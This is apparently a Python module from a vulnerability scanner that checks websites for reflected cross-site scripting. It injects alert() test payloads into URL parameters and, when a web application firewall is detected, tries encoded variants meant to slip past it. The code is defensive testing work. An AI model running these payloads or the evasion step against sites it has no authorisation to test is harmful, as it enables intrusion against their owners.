"""XSS检测POC"""

from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_MEDIUM


class XSSPOC(BasePOC):
    tags = ["xss"]
    name = "跨站脚本攻击(XSS)"
    severity = SEVERITY_MEDIUM
    category = "注入漏洞"

    DEFAULT_PARAMS = [
        "q", "s", "search", "keyword", "name", "id", "page",
        "callback", "redirect",
    ]

    PAYLOADS = [
        "<script>alert('xss')</script>",
        "<img src=x onerror=alert('xss')>",
        '\"><script>alert(\'xss\')</script>',
        "'><script>alert('xss')</script>",
        "javascript:alert('xss')",
    ]

    async def check(self) -> Optional[bool]:
        points = await self.discover_insertion_points()
        if points:
            return await self._check_with_points(points)
        return await self._check_legacy()

    # ------------------------------------------------------------------ #
    # 插入点驱动检测
    # ------------------------------------------------------------------ #

    async def _check_with_points(self, points) -> Optional[bool]:
        # WAF 检测 → 生成 Ghost Bits 编码变体
        _ghost_payloads = []
        if self.http.waf_detected:
            for p in self.PAYLOADS:
                try:
                    _ghost_payloads.extend(self.encode_payload(p))
                except Exception:
                    pass
        all_payloads = self.PAYLOADS + [gp for gp in _ghost_payloads if gp not in self.PAYLOADS]

        for point in points:
            # path/fragment 对反射型XSS意义不大
            if point.location in ("path", "fragment"):
                continue

            for payload in all_payloads:
                new_url, kwargs = point.inject(payload)
                resp = await self.http.request(
                    point.method, new_url, use_cache=False, **kwargs,
                )
                if resp and payload in resp["text"]:
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=new_url,
                        detail=(
                            f"参数 {point.name} ({point.location}) "
                            f"可能存在反射型XSS"
                        ),
                        evidence=f"Payload: {payload}\n在响应中直接回显",
                        solution="对用户输入进行HTML实体编码输出，使用CSP策略",
                        request_raw=resp.get("request_raw", ""),
                        response_raw=resp.get("response_raw", ""),
                    ))
                    return True
        return None

    # ------------------------------------------------------------------ #
    # 传统硬编码参数检测（回退兼容）
    # ------------------------------------------------------------------ #

    async def _check_legacy(self) -> Optional[bool]:
        # WAF 检测 → 生成 Ghost Bits 编码变体
        _ghost_payloads = []
        if self.http.waf_detected:
            for p in self.PAYLOADS:
                try:
                    _ghost_payloads.extend(self.encode_payload(p))
                except Exception:
                    pass
        all_payloads = self.PAYLOADS + [gp for gp in _ghost_payloads if gp not in self.PAYLOADS]

        for param in self.get_params(self.DEFAULT_PARAMS):
            for payload in all_payloads:
                url = f"{self.target.url}?{param}={payload}"
                resp = await self.http.get(url)
                if resp and payload in resp["text"]:
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=url,
                        detail=f"参数 {param} 可能存在反射型XSS",
                        evidence=f"Payload: {payload}\n在响应中直接回显",
                        solution="对用户输入进行HTML实体编码输出，使用CSP策略",
                        request_raw=resp.get("request_raw", ""),
                        response_raw=resp.get("response_raw", ""),
                    ))
                    return True
        return None
